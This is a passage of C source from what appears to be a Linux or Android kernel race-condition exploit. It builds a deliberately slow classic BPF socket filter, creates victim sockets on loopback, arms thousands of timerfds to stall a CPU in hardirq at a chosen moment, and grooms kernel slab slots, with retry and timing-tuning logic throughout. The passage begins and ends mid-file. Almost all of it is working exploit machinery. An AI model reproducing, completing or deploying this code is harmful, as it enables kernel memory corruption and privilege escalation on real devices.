	atomic_int mb_start;
	atomic_ulong mb_count;
	atomic_ulong mp_count;
	atomic_int mb_helper_ready;
	atomic_int mb_helper_error;
	atomic_int mb_stop;
};

struct distinct_dual_lane {
	atomic_int ready;
	atomic_int go;
	atomic_int cancel;
	atomic_int done;
	struct sockaddr_in6 destination;
	struct distinct_old_arg *old;
	uint64_t start_ns;
	uint64_t deadline_ns;
	int fd;
	int cpu;
	bool sender;
	bool l_done;
	bool v_done;
	bool l_before_v;
	bool peer_inflight_at_v;
	bool peer_inflight_sampled;
	int first_connect_errno;
	int final_error;
	ssize_t early_l;
	ssize_t early_v;
	ssize_t late_l;
	ssize_t late_v;
	uint64_t connect_start_ns;
	uint64_t connect_return_ns;
	uint64_t connected_ns;
	uint64_t v_send_ns;
	int accepted_fd;
	bool listener_mode;
};

struct decoy_set;

struct distinct_aux_arg {
	struct pair *pair;
	struct decoy_set *decoys;
	atomic_int ready;
	atomic_int l_done;
	atomic_int phase;
	atomic_int b_done;
	atomic_int release;
	atomic_int error;
	atomic_int q_closed;
	int cpu;
	int b_cpu;
	int close_fd;
};

struct distinct_race_result {
	int victim_fd;
	int q_fd;
	int old_fd;
	unsigned int attempt;
	unsigned int victim_ooo;
	struct {
		int victim_fd;
		int q_fd;
		int old_fd;
	} held[DISTINCT_MAX_ATTEMPTS];
	unsigned int held_count;
	bool hazardous;
	bool quarantine_required;
};

static _Noreturn void distinct_quarantine(const char *reason, bool success);
static void pause_retain(const char *why);
static int diag_prepurge(int victim_fd, int stage_kind, unsigned int slot,
			 unsigned int attempt);
static void keeper_hold_fd(int fd);
static int keeper_hold_fds(const int *fds, unsigned int count);
static int keeper_hold_all_sockets(void);
static void release_safe_pools(void);
static unsigned int g_keeper_hold_failures;
static int full_prime_fclone_slab(int cpu);
static bool shell_slab_gate_enabled(void);
static bool keeper_available(void);
static int full_drain_topup_guards(void);

static int distinct_futex_wait(atomic_int *word, int expected)
{
	struct timespec timeout = { .tv_sec = 0, .tv_nsec = 10000000 };
	int *address = (int *)(void *)word;

#if defined(UAR32_TIME64)
	{
		struct uar32_ktimespec kt;

		kt.sec = (int64_t)timeout.tv_sec;
		kt.nsec = (int64_t)timeout.tv_nsec;
		if (syscall(UAR_SYS_FUTEX, address, FUTEX_WAIT_PRIVATE,
			    expected, &kt, NULL, 0) == 0)
			return 0;
	}
#else
	if (syscall(UAR_SYS_FUTEX, address, FUTEX_WAIT_PRIVATE, expected,
		    &timeout, NULL, 0) == 0)
		return 0;
#endif
	if (errno == EAGAIN || errno == EINTR || errno == ETIMEDOUT)
		return 0;
	return errno;
}

static void distinct_futex_wake(atomic_int *word)
{
	int *address = (int *)(void *)word;

	(void)syscall(UAR_SYS_FUTEX, address, FUTEX_WAKE_PRIVATE, INT_MAX,
		      NULL, NULL, 0);
}

static bool distinct_wait_nonzero(atomic_int *word, uint64_t deadline_ns)
{
	while (atomic_load_explicit(word, memory_order_acquire) == 0) {
		if (interrupted != 0 || monotonic_ns() >= deadline_ns)
			return false;
		cpu_relax_local();
	}
	return true;
}

static void distinct_choose_cpus(int *old_cpu, int *morph_cpu,
				 int *v_cpu, int *q_cpu,
				 unsigned int *count)
{
	cpu_set_t allowed;
	int cpu;

	*old_cpu = -1;
	*morph_cpu = -1;
	*v_cpu = -1;
	*q_cpu = -1;
	*count = 0;
	CPU_ZERO(&allowed);
	if (sched_getaffinity(0, sizeof(allowed), &allowed) != 0)
		return;
	for (cpu = 0; cpu < CPU_SETSIZE; cpu++) {
		if (!CPU_ISSET(cpu, &allowed))
			continue;
		if (*old_cpu < 0)
			*old_cpu = cpu;
		else if (*morph_cpu < 0)
			*morph_cpu = cpu;
		else if (*v_cpu < 0)
			*v_cpu = cpu;
		else if (*q_cpu < 0)
			*q_cpu = cpu;
		(*count)++;
	}
}

static struct sock_filter *distinct_build_hot_filter(unsigned int x_divs)
{
	struct sock_filter *program;
	size_t index = 0;
	size_t jump_over_hot;
	size_t classifier;
	unsigned int remaining;
	unsigned int i;

	program = calloc(BPF_MAXINSNS, sizeof(*program));
	if (program == NULL)
		return NULL;
	program[index++] = filter_instruction(BPF_LD | BPF_B | BPF_ABS,
						  0, 0, 12);
	program[index++] = filter_instruction(BPF_ALU | BPF_RSH | BPF_K,
						  0, 0, 4);
	program[index++] = filter_instruction(BPF_ALU | BPF_LSH | BPF_K,
						  0, 0, 2);
	program[index++] = filter_instruction(BPF_MISC | BPF_TAX, 0, 0, 0);
	program[index++] = filter_instruction(BPF_LD | BPF_W | BPF_LEN,
						  0, 0, 0);
	program[index++] = filter_instruction(BPF_JMP | BPF_JGT | BPF_X,
						  1, 0, 0);
	program[index++] = filter_instruction(BPF_RET | BPF_K, 0, 0,
						  UINT32_MAX);
	program[index++] = filter_instruction(BPF_LD | BPF_B | BPF_IND,
						  0, 0, 0);
	program[index++] = filter_instruction(BPF_JMP | BPF_JEQ | BPF_K,
						  1, 0, (uint32_t)'P');
	jump_over_hot = index++;

	remaining = CBPF_HOT_INSNS - 1U;
	for (i = 0; i < DISTINCT_PAY_OFFSETS; i++)
		program[index++] = filter_instruction(BPF_LD | BPF_W | BPF_ABS,
							  0, 0, SKF_AD_OFF +
							  SKF_AD_PAY_OFFSET);
	remaining -= DISTINCT_PAY_OFFSETS;
	program[index++] = filter_instruction(BPF_LD | BPF_B | BPF_IND,
						  0, 0, 0);
	remaining--;
	if (x_divs != 0U) {
		program[index++] = filter_instruction(BPF_LDX | BPF_IMM,
						  0, 0, 1);
		remaining--;
		for (i = 0; i < x_divs; i++)
			program[index++] = filter_instruction(
				BPF_ALU | BPF_DIV | BPF_X, 0, 0, 0);
		remaining -= x_divs;
	}
	for (i = 0; i < remaining; i++)
		program[index++] = filter_instruction(BPF_ALU | BPF_MOD | BPF_K,
							  0, 0, UINT32_MAX);
	program[index++] = filter_instruction(BPF_ALU | BPF_LSH | BPF_K,
						  0, 0, 16);
	program[index++] = filter_instruction(BPF_RET | BPF_A, 0, 0, 0);

	classifier = index;
	if (classifier <= jump_over_hot + 1U ||
	    classifier - jump_over_hot - 1U > UINT32_MAX)
		goto malformed;
	program[jump_over_hot] = filter_instruction(BPF_JMP | BPF_JA, 0, 0,
		(uint32_t)(classifier - jump_over_hot - 1U));
	program[index++] = filter_instruction(BPF_JMP | BPF_JEQ | BPF_K,
						  0, 1, (uint32_t)'L');
	program[index++] = filter_instruction(BPF_RET | BPF_K, 0, 0, 0);
	program[index++] = filter_instruction(BPF_RET | BPF_K, 0, 0,
						  UINT32_MAX);
	if (index != BPF_MAXINSNS)
		goto malformed;
	return program;

malformed:
	free(program);
	errno = EINVAL;
	return NULL;
}

static int distinct_make_victim(const struct sock_filter *filter,
				uint16_t port,
				struct sockaddr_in6 *bound_address)
{
	struct sockaddr_in6 address;
	socklen_t length = sizeof(*bound_address);
	int fd;
	int saved;
	int one = 1;
	int zero = 0;
	int timeout_ms = DISTINCT_RETAIN_TIMEOUT_MS;

	fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (fd < 0)
		return -errno;
	if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_IPV6, IPV6_V6ONLY, &zero, sizeof(zero)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_DEFER_ACCEPT, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, &timeout_ms,
		       sizeof(timeout_ms)) != 0) {
		saved = errno;
		goto failure;
	}
	memset(&address, 0, sizeof(address));
	address.sin6_family = AF_INET6;
	address.sin6_port = htons(port);
	address.sin6_addr = in6addr_any;
	if (bind(fd, (struct sockaddr *)&address, sizeof(address)) != 0 ||
	    listen(fd, 16) != 0) {
		saved = errno;
		goto failure;
	}
	saved = attach_hot_filter(fd, filter);
	if (saved != 0)
		goto failure;
	if (getsockname(fd, (struct sockaddr *)bound_address, &length) != 0) {
		saved = errno;
		goto failure;
	}
	bound_address->sin6_addr = in6addr_loopback;
	return fd;

failure:
	close(fd);
	return -saved;
}

static int distinct_make_q(uint16_t port,
			   struct sockaddr_in6 *bound_address)
{
	socklen_t length = sizeof(*bound_address);
	int fd;
	int one = 1;
	int timeout_ms = DISTINCT_RETAIN_TIMEOUT_MS;

	fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (fd < 0)
		return -errno;
	if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) != 0 ||
	    setsockopt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, &timeout_ms,
		       sizeof(timeout_ms)) != 0) {
		int saved = errno;

		close(fd);
		return -saved;
	}
	memset(bound_address, 0, sizeof(*bound_address));
	bound_address->sin6_family = AF_INET6;
	bound_address->sin6_port = htons(port);
	bound_address->sin6_addr = in6addr_loopback;
	if (bind(fd, (struct sockaddr *)bound_address,
		 sizeof(*bound_address)) != 0 ||
	    getsockname(fd, (struct sockaddr *)bound_address, &length) != 0) {
		int saved = errno;

		close(fd);
		return -saved;
	}
	return fd;
}

static void distinct_old_init(struct distinct_old_arg *argument,
			      uint16_t port, int cpu)
{
	memset(argument, 0, sizeof(*argument));
	atomic_init(&argument->ready, 0);
	atomic_init(&argument->go, 0);
	atomic_init(&argument->cancel, 0);
	atomic_init(&argument->armed, 0);
	atomic_init(&argument->done, 0);
	atomic_init(&argument->error, 0);
	atomic_init(&argument->storm_armed, 0);
	__atomic_store_n(&argument->storm_expire_ns, 0, __ATOMIC_RELAXED);
	atomic_init(&argument->mb_start, 0);
	atomic_init(&argument->mb_count, 0);
	atomic_init(&argument->mp_count, 0);
	atomic_init(&argument->mb_helper_ready, 0);
	atomic_init(&argument->mb_helper_error, 0);
	atomic_init(&argument->mb_stop, 0);
	argument->port = port;
	argument->cpu = cpu;
	argument->fd = -1;
}

/* Application-domain timing amplifier: arm a large pool of timerfds on the
 * old CPU so their simultaneous hrtimer expiry stalls that CPU in hardirq
 * long enough for the V/Q connection to handshake while the classic BPF
 * socket filter is paused mid-execution. */
static int *g_storm_fds;
static unsigned int g_storm_count;
static bool g_storm_enabled;
static uint64_t g_storm_lead_ns = UINT64_C(15000000);
static uint64_t g_storm_send_before_ns = UINT64_C(80000);
/* Previous timerfd_settime arming duration.  Re-arming thousands of timerfds
 * takes 15-55 ms under load, which can exceed the old fixed 15 ms lead and
 * let the storm expire before old sends P; size the lead from the measured
 * setup cost and keep a retry loop when a loaded setup still overruns it. */
static uint64_t g_storm_setup_ns;
/* Per-attempt send-before override (sweeps around STORM_SEND_BEFORE_US so
 * loaded-CPU path-length variation still lands the storm inside the old
 * packet's BPF processing window). */
static uint64_t g_storm_attempt_send_before_ns;
/* The qslot probe is split into two phases so TCP ACK latency can never push
 * its release past the race target: arm all 512 guards early (well before
 * target), then after lane->go drains the final 32 guards that open the
 * active slab slots.  QSLOT_ARM_WINDOW_NS is how early the arm starts. */
#define QSLOT_ARM_WINDOW_NS UINT64_C(65000000)
static uint64_t g_qslot_target_ns;
static uint64_t g_qslot_arm_ns;
static uint64_t g_qslot_drain_ns;
static uint64_t g_qslot_last_dur_ns;

/*
 * Run the slot-probe callback from the pinned q_lane sender thread just
 * before the race timing point.  The old thread publishes storm_expire_ns
 * as soon as its timerfds are armed, about 15 ms before the target send time.
 * Starting the probe budget nanoseconds before target makes it finish close
 * to target/main go, shrinking the window in which unrelated background
 * TCP allocations on q_cpu could steal free slots in the controlled slab.
 */
static int distinct_qslot_timed_probe(struct distinct_dual_lane *lane)
{
	uint64_t deadline;
	uint64_t expire = 0;
	unsigned int spins = 0;
	int pass;

	if (!lane->sender || distinct_dual_qslot_hook == NULL)
		return 0;
	if (!g_storm_enabled || lane->old == NULL)
		return distinct_dual_qslot_hook();
	deadline = monotonic_ns() + UINT64_C(2000000000);
	for (;;) {
		struct timespec poll_ts = { .tv_sec = 0, .tv_nsec = 200000 };

		expire = __atomic_load_n(&lane->old->storm_expire_ns,
					 __ATOMIC_ACQUIRE);
		if (expire != 0)
			break;
		if (atomic_load_explicit(&lane->cancel,
					 memory_order_acquire) != 0 ||
		    stopping())
			return ECANCELED;
		if (atomic_load_explicit(&lane->go,
					 memory_order_acquire) != 0 ||
		    atomic_load_explicit(&lane->old->error,
					 memory_order_acquire) != 0 ||
		    atomic_load_explicit(&lane->old->armed,
					 memory_order_acquire) != 0 ||
		    monotonic_ns() >= deadline)
			return distinct_dual_qslot_hook();
		/* COOL_MS plus the old thread's timerfd arm can take up to
		 * ~150 ms before storm_expire_ns is published; poll at 200 us
		 * instead of spinning on q_cpu. */
		(void)nanosleep(&poll_ts, NULL);
	}
	if (atomic_load_explicit(&lane->cancel, memory_order_acquire) != 0 ||
	    stopping())
		return ECANCELED;
	for (pass = 0; pass < 2; pass++) {
		uint64_t sb_attempt = __atomic_load_n(
			&g_storm_attempt_send_before_ns, __ATOMIC_ACQUIRE);
		uint64_t send_before = sb_attempt != 0 ?
			sb_attempt : g_storm_send_before_ns;
		uint64_t target = expire > send_before ?
			expire - send_before : 0;
		uint64_t start_at = target > QSLOT_ARM_WINDOW_NS ?
			target - QSLOT_ARM_WINDOW_NS : 0;
		uint64_t now = monotonic_ns();
		uint64_t cur;
		uint64_t t1;
		uint64_t arm_ns;
		int err;

		while (now < start_at) {
			if (atomic_load_explicit(&lane->cancel,
						 memory_order_acquire) != 0 ||
			    stopping())
				return ECANCELED;
			if (atomic_load_explicit(&lane->go,
						 memory_order_acquire) != 0)
				break;
			cur = __atomic_load_n(&lane->old->storm_expire_ns,
					      __ATOMIC_ACQUIRE);
			if (cur != 0 && cur != expire) {
				expire = cur;
				break;
			}
			if (start_at > now + UINT64_C(1000000)) {
				uint64_t wake =
					start_at - UINT64_C(1000000);
				struct timespec ts;

				ts.tv_sec = (time_t)(wake /
						     UINT64_C(1000000000));
				ts.tv_nsec = (long)(wake %
						    UINT64_C(1000000000));
				while (clock_nanosleep(CLOCK_MONOTONIC,
						       TIMER_ABSTIME, &ts,
						       NULL) != 0 &&
				       errno == EINTR) {
					if (atomic_load_explicit(
						    &lane->cancel,
						    memory_order_acquire) != 0 ||
					    stopping())
						return ECANCELED;
				}
			} else {
				cpu_relax_local();
				if ((++spins & 0xffU) == 0U)
					sched_yield();
			}
			now = monotonic_ns();
		}
		if (atomic_load_explicit(&lane->cancel,
					 memory_order_acquire) != 0 ||
		    stopping())
			return ECANCELED;
		if (atomic_load_explicit(&lane->go,
					 memory_order_acquire) != 0)
			break;
		cur = __atomic_load_n(&lane->old->storm_expire_ns,
				      __ATOMIC_ACQUIRE);
		if (cur != 0 && cur != expire) {
			expire = cur;
			continue;
		}
		target = expire > send_before ? expire - send_before : 0;
		start_at = target > QSLOT_ARM_WINDOW_NS ?
			target - QSLOT_ARM_WINDOW_NS : 0;
		if (monotonic_ns() < start_at)
			continue;
		__atomic_store_n(&g_qslot_target_ns, target,
				 __ATOMIC_RELEASE);
		err = distinct_dual_qslot_hook();
		t1 = monotonic_ns();
		arm_ns = __atomic_load_n(&g_qslot_arm_ns, __ATOMIC_ACQUIRE);
		__atomic_store_n(&g_qslot_last_dur_ns, arm_ns,
				 __ATOMIC_RELAXED);
		if (err != 0)
			return err;
		fprintf(stderr,
			"QSLOT_PROBE dur_us=%llu budget_us=%llu to_target_us=%lld cpu=%d\n",
			(unsigned long long)(arm_ns / 1000U),
			(unsigned long long)(QSLOT_ARM_WINDOW_NS / 1000U),
			(long long)((int64_t)t1 - (int64_t)target) / 1000,
			sched_getcpu());
		cur = __atomic_load_n(&lane->old->storm_expire_ns,
				      __ATOMIC_ACQUIRE);
		if (cur != 0 && cur != expire && pass == 0) {
			expire = cur;
			continue;
		}
		return 0;
	}
	if (atomic_load_explicit(&lane->cancel, memory_order_acquire) != 0 ||
	    stopping())
		return ECANCELED;
	{
		int err;
		uint64_t arm_ns;

		__atomic_store_n(&g_qslot_target_ns, 0, __ATOMIC_RELEASE);
		err = distinct_dual_qslot_hook();
		if (err != 0)
			return err;
		arm_ns = __atomic_load_n(&g_qslot_arm_ns, __ATOMIC_ACQUIRE);
		__atomic_store_n(&g_qslot_last_dur_ns, arm_ns,
				 __ATOMIC_RELAXED);
		fprintf(stderr,
			"QSLOT_PROBE dur_us=%llu budget_us=%llu to_target_us=na cpu=%d\n",
			(unsigned long long)(arm_ns / 1000U),
			(unsigned long long)(QSLOT_ARM_WINDOW_NS / 1000U),
			sched_getcpu());
	}
	return 0;
}

static void distinct_storm_prepare(void)
{
	unsigned long wanted = 6000UL;
	const char *e;
	unsigned int made = 0;

	if (g_storm_fds != NULL)
		return;
	e = getenv("STORM_TIMERS");
	if (e != NULL)
		wanted = strtoul(e, NULL, 0);
	if (wanted == 0UL) {
		g_storm_enabled = false;
		fprintf(stderr, "STORM_PREPARE disabled\n");
		return;
	}
	e = getenv("STORM_LEAD_US");
	if (e != NULL && strtoul(e, NULL, 0) != 0UL)
		g_storm_lead_ns = strtoull(e, NULL, 0) * UINT64_C(1000);
	e = getenv("STORM_SEND_BEFORE_US");
	if (e != NULL)
		g_storm_send_before_ns = strtoull(e, NULL, 0) * UINT64_C(1000);
	if (wanted > 60000UL)
		wanted = 60000UL;
	g_storm_fds = calloc(wanted, sizeof(int));
	if (g_storm_fds == NULL) {
		g_storm_enabled = false;
		fprintf(stderr, "STORM_PREPARE calloc_failed\n");
		return;
	}
	for (; made < wanted; made++) {
		int fd = timerfd_create(CLOCK_MONOTONIC, 0);

		if (fd < 0)
			break;
		g_storm_fds[made] = fd;
	}
	g_storm_count = made;
	g_storm_enabled = made >= 100U;
	fprintf(stderr, "STORM_PREPARE requested=%lu made=%u lead_us=%llu send_before_us=%llu enabled=%d\n",
		wanted, made,
		(unsigned long long)(g_storm_lead_ns / 1000ULL),
		(unsigned long long)(g_storm_send_before_ns / 1000ULL),
		g_storm_enabled ? 1 : 0);
}

static void distinct_storm_cleanup(void)
{
	unsigned int i;

	if (g_storm_fds == NULL)
		return;
	for (i = 0; i < g_storm_count; i++)
		if (g_storm_fds[i] >= 0)
			(void)close(g_storm_fds[i]);
	free(g_storm_fds);
	g_storm_fds = NULL;
	g_storm_count = 0;
	g_storm_enabled = false;
}

static void *distinct_old_thread(void *opaque)
{
	struct distinct_old_arg *argument = opaque;
	struct sockaddr_in6 address;
	int error_number;

	(void)pthread_setname_np(pthread_self(), "distinct-old");
	error_number = pin_current_thread(argument->cpu);
	if (error_number != 0)
		goto failure;
	memset(&address, 0, sizeof(address));
	address.sin6_family = AF_INET6;
	address.sin6_addr = in6addr_loopback;
	address.sin6_port = htons(argument->port);
	argument->fd = socket(AF_INET6,
			      SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (argument->fd < 0) {
		error_number = errno;
		goto failure;
	}
	error_number = set_integer_option(argument->fd, IPPROTO_TCP,
					  TCP_NODELAY, 1);
	if (error_number != 0)
		goto failure;
	if (lab_old_payload != NULL) {
		int old_sndbuf = 8 * 1024 * 1024;
		(void)setsockopt(argument->fd, SOL_SOCKET, SO_SNDBUF,
				 &old_sndbuf, sizeof(old_sndbuf));
	}
	error_number = connect_until(argument->fd, (struct sockaddr *)&address,
				     sizeof(address),
				     deadline_after_ms(CONNECT_TIMEOUT_MS));
	if (error_number != 0)
		goto failure;
	/* Keep the process CFS nice -20: the old thread must not be
	 * preempted during the timer-storm lead window on a loaded device
	 * (and stays bounded CFS, never SCHED_FIFO). */
	atomic_store_explicit(&argument->ready, 1, memory_order_release);
	while (atomic_load_explicit(&argument->go, memory_order_acquire) == 0) {
		if (atomic_load_explicit(&argument->cancel,
					 memory_order_relaxed) != 0 || stopping()) {
			error_number = ECANCELED;
			goto failure;
		}
		(void)distinct_futex_wait(&argument->go, 0);
	}
	if (atomic_load_explicit(&argument->cancel,
				 memory_order_acquire) != 0) {
		error_number = ECANCELED;
		goto failure;
	}
	if (g_storm_enabled) {
		struct itimerspec its;
		uint64_t expire = 0;
		uint64_t sb_attempt = __atomic_load_n(
			&g_storm_attempt_send_before_ns, __ATOMIC_ACQUIRE);
		uint64_t send_before = sb_attempt != 0 ?
			sb_attempt : g_storm_send_before_ns;
		unsigned int storm_index;
		int timing_try;

		for (timing_try = 0; timing_try < 4; timing_try++) {
			uint64_t target;
			uint64_t reserve = distinct_dual_qslot_hook != NULL ?
				QSLOT_ARM_WINDOW_NS + UINT64_C(10000000) :
				UINT64_C(1000000);
			int arm_try;

			for (arm_try = 0; arm_try < 4; arm_try++) {
				uint64_t est = g_storm_setup_ns;
				uint64_t margin = send_before +
					(distinct_dual_qslot_hook != NULL ?
					 UINT64_C(80000000) :
					 UINT64_C(15000000));
				uint64_t need = est != 0 ?
					est + margin :
					UINT64_C(100000000);
				uint64_t lead = g_storm_lead_ns;
				uint64_t arm_start, setup;

				if (lead < need)
					lead = need;
				expire = monotonic_ns() + lead;
				memset(&its, 0, sizeof(its));
				its.it_value.tv_sec =
					(time_t)(expire /
						 UINT64_C(1000000000));
				its.it_value.tv_nsec =
					(long)(expire %
					       UINT64_C(1000000000));
				arm_start = monotonic_ns();
				for (storm_index = 0;
				     storm_index < g_storm_count;
				     storm_index++)
					(void)timerfd_settime(
						g_storm_fds[storm_index],
						TFD_TIMER_ABSTIME, &its, NULL);
				setup = monotonic_ns() - arm_start;
				g_storm_setup_ns = setup;
				if (monotonic_ns() + send_before + reserve <
				    expire)
					break;
			}
			__atomic_store_n(&argument->storm_expire_ns, expire,
					 __ATOMIC_RELEASE);
			target = expire > send_before ?
				expire - send_before : 0;
			{
				uint64_t now = monotonic_ns();

				if (target > now + UINT64_C(10000000)) {
					uint64_t wake =
						target - UINT64_C(10000000);
					struct timespec ts;

					ts.tv_sec = (time_t)(wake /
						UINT64_C(1000000000));
					ts.tv_nsec = (long)(wake %
						UINT64_C(1000000000));
					while (clock_nanosleep(
							CLOCK_MONOTONIC,
							TIMER_ABSTIME, &ts,
							NULL) != 0 &&
					       errno == EINTR) {
						if (atomic_load_explicit(
							    &argument->cancel,
							    memory_order_acquire) != 0 ||
						    stopping()) {
							error_number =
								ECANCELED;
							goto failure;
						}
					}
				}
			}
			while (monotonic_ns() < target) {
				if (atomic_load_explicit(
					    &argument->cancel,
					    memory_order_acquire) != 0 ||
				    stopping()) {
					error_number = ECANCELED;
					goto failure;
				}
				cpu_relax_local();
			}
			/* The storm expiry is anchored to target, so the send
			 * syscall must start within a few microseconds of it.
			 * If the old thread was delayed (busy CPU / hardirq),
			 * send_before would elapse before the filter hot path
			 * and the storm would fire too early; re-arm and retry
			 * instead of accepting a late send. */
			{
				uint64_t started = monotonic_ns();

				if (started <= target + UINT64_C(10000) &&
				    started + UINT64_C(20000) <= expire)
					break;
			}
		}
		atomic_store_explicit(&argument->storm_armed, 1,
				      memory_order_release);
	}
	atomic_store_explicit(&argument->armed, 1, memory_order_release);
	if (lab_old_delay_us != 0U)
		busy_wait_us(lab_old_delay_us);
	argument->send_start_ns = monotonic_ns();
	error_number = send_once(argument->fd,
				 lab_old_payload != NULL ?
					 (const void *)lab_old_payload :
					 (const void *)"P",
				 lab_old_payload != NULL ?
					 lab_old_payload_len : 1U);
	argument->send_end_ns = monotonic_ns();
	if (error_number != 0)
		atomic_store_explicit(&argument->error, error_number,
				      memory_order_release);
	atomic_store_explicit(&argument->done, 1, memory_order_release);
	return NULL;

failure:
	atomic_store_explicit(&argument->error,
			      error_number != 0 ? error_number : EIO,
			      memory_order_release);
	atomic_store_explicit(&argument->storm_armed, 1, memory_order_release);
	atomic_store_explicit(&argument->ready, 1, memory_order_release);
	atomic_store_explicit(&argument->armed, 1, memory_order_release);
	atomic_store_explicit(&argument->done, 1, memory_order_release);
	return NULL;
}

#ifdef PHONE_CHILD_OLD
#ifndef MEMBARRIER_CMD_PRIVATE_EXPEDITED
#define MEMBARRIER_CMD_PRIVATE_EXPEDITED (1 << 3)
#define MEMBARRIER_CMD_REGISTER_PRIVATE_EXPEDITED (1 << 4)
#endif

#ifdef PHONE_MEMBARRIER
struct distinct_mb_arg {
	struct distinct_old_arg *argument;
	int cpu;
};

static void *distinct_old_mb_worker(void *opaque)
{
	struct distinct_mb_arg *mb = opaque;
	struct distinct_old_arg *argument = mb->argument;
	cpu_set_t set;

	atomic_fetch_add_explicit(&argument->mb_helper_ready, 1,
				  memory_order_release);
	CPU_ZERO(&set);
	CPU_SET(mb->cpu, &set);
	(void)sched_setaffinity(0, sizeof(set), &set);
	while (!atomic_load_explicit(&argument->mb_start,
				     memory_order_acquire) &&
	       !atomic_load_explicit(&argument->mb_stop,
				     memory_order_acquire))
		cpu_relax_local();
	if (atomic_load_explicit(&argument->mb_stop, memory_order_acquire))
		return NULL;
	while (!atomic_load_explicit(&argument->mb_stop,
				     memory_order_acquire))
		if (syscall(SYS_membarrier,
			    MEMBARRIER_CMD_PRIVATE_EXPEDITED, 0, 0) == 0)
			atomic_fetch_add_explicit(&argument->mb_count, 1,
						  memory_order_relaxed);
	return NULL;
}
#endif

#ifdef PHONE_MPROTECT
struct distinct_mp_arg {
	struct distinct_old_arg *argument;
	int cpu;
	void *page;
	size_t length;
};

static void *distinct_old_mp_worker(void *opaque)
{
	struct distinct_mp_arg *mp = opaque;
	struct distinct_old_arg *argument = mp->argument;
	cpu_set_t set;
	int prot = PROT_READ;

	CPU_ZERO(&set);
	CPU_SET(mp->cpu, &set);
	(void)sched_setaffinity(0, sizeof(set), &set);
	for (size_t offset = 0; offset < mp->length; offset += 4096U)
		((volatile unsigned char *)mp->page)[offset] = 1U;
	atomic_fetch_add_explicit(&argument->mb_helper_ready, 1,
				  memory_order_release);
	while (!atomic_load_explicit(&argument->mb_start,
				     memory_order_acquire) &&
	       !atomic_load_explicit(&argument->mb_stop,
				     memory_order_acquire))
		cpu_relax_local();
	if (atomic_load_explicit(&argument->mb_stop, memory_order_acquire))
		return NULL;
	while (!atomic_load_explicit(&argument->mb_stop,
				     memory_order_acquire)) {
		if (mprotect(mp->page, mp->length, prot) == 0)
			atomic_fetch_add_explicit(&argument->mp_count, 1,
						  memory_order_relaxed);
		prot = prot == PROT_READ ? PROT_NONE : PROT_READ;
	}
	return NULL;
}
#endif

static void distinct_child_close_inherited_fds(void)
{
#ifdef __NR_close_range
	if (syscall(__NR_close_range, 3U, ~0U, 0) == 0)
		return;
#endif
	{
		struct rlimit limit;
		unsigned int max_fd = 4096U;
		unsigned int fd;

		if (getrlimit(RLIMIT_NOFILE, &limit) == 0 &&
		    limit.rlim_cur < (rlim_t)max_fd)
			max_fd = (unsigned int)limit.rlim_cur;
		for (fd = 3U; fd < max_fd; fd++)
			(void)close((int)fd);
	}
}

static pid_t distinct_spawn_old_process(struct distinct_old_arg *argument)
{
	pid_t pid = fork();

	if (pid == 0) {
		int helpers_created = 0;
		uint64_t wait_deadline;

		distinct_child_close_inherited_fds();
		wait_deadline = monotonic_ns() + UINT64_C(200000000);
#ifdef PHONE_MEMBARRIER
		pthread_t helpers[2];
		struct distinct_mb_arg mb_args[2];
		int helper_error;

		if (syscall(SYS_membarrier,
			    MEMBARRIER_CMD_REGISTER_PRIVATE_EXPEDITED,
			    0, 0) == 0) {
			for (int i = 0; i < 2; i++) {
				mb_args[i].argument = argument;
				mb_args[i].cpu = i;
				helper_error = pthread_create(
					&helpers[i], NULL,
					distinct_old_mb_worker, &mb_args[i]);
				if (helper_error == 0) {
					helpers_created++;
				} else {
					atomic_store_explicit(
						&argument->mb_helper_error,
						helper_error,
						memory_order_release);
				}
			}
		} else {
			atomic_store_explicit(&argument->mb_helper_error,
					      -EPERM, memory_order_release);
		}
#endif
#ifdef PHONE_MPROTECT
		pthread_t mp_helpers[2];
		struct distinct_mp_arg mp_args[2];
		for (int i = 0; i < 2; i++) {
			int helper_error;
			void *page;

			page = mmap_compat(2U * 1024U * 1024U,
				    PROT_READ | PROT_WRITE,
				    MAP_PRIVATE | MAP_ANONYMOUS);
			if (page == MAP_FAILED)
				continue;
			mp_args[i].argument = argument;
			mp_args[i].cpu = i;
			mp_args[i].page = page;
			mp_args[i].length = 2U * 1024U * 1024U;
			helper_error = pthread_create(
				&mp_helpers[i], NULL,
				distinct_old_mp_worker, &mp_args[i]);
			if (helper_error == 0) {
				helpers_created++;
			} else {
				atomic_store_explicit(
					&argument->mb_helper_error,
					helper_error,
					memory_order_release);
			}
		}
#endif
		while (helpers_created > 0 &&
		       atomic_load_explicit(&argument->mb_helper_ready,
					    memory_order_acquire) <
			       helpers_created &&
		       monotonic_ns() < wait_deadline)
			cpu_relax_local();
		(void)distinct_old_thread(argument);
#ifdef PHONE_OLD_HOLD
		atomic_store_explicit(&argument->mb_stop, 1,
				      memory_order_release);
		for (;;)
			pause();
#else
		argument->fd = -1;
		_exit(0);
#endif
	}
	return pid;
}
#endif

static void distinct_lane_init(struct distinct_dual_lane *lane, int fd,
			       int cpu, bool sender,
			       const struct sockaddr_in6 *destination,
			       struct distinct_old_arg *old)
{
	memset(lane, 0, sizeof(*lane));
	atomic_init(&lane->ready, 0);
	atomic_init(&lane->go, 0);
	atomic_init(&lane->cancel, 0);
	atomic_init(&lane->done, 0);
	lane->fd = fd;
	lane->cpu = cpu;
	lane->sender = sender;
	lane->destination = *destination;
	lane->old = old;
	lane->early_l = -1;
	lane->early_v = -1;
	lane->late_l = -1;
	lane->late_v = -1;
	lane->accepted_fd = -1;
	lane->listener_mode = false;
}

static void distinct_sample_v(struct distinct_dual_lane *lane, ssize_t sent,
			      bool early)
{
	if (early)
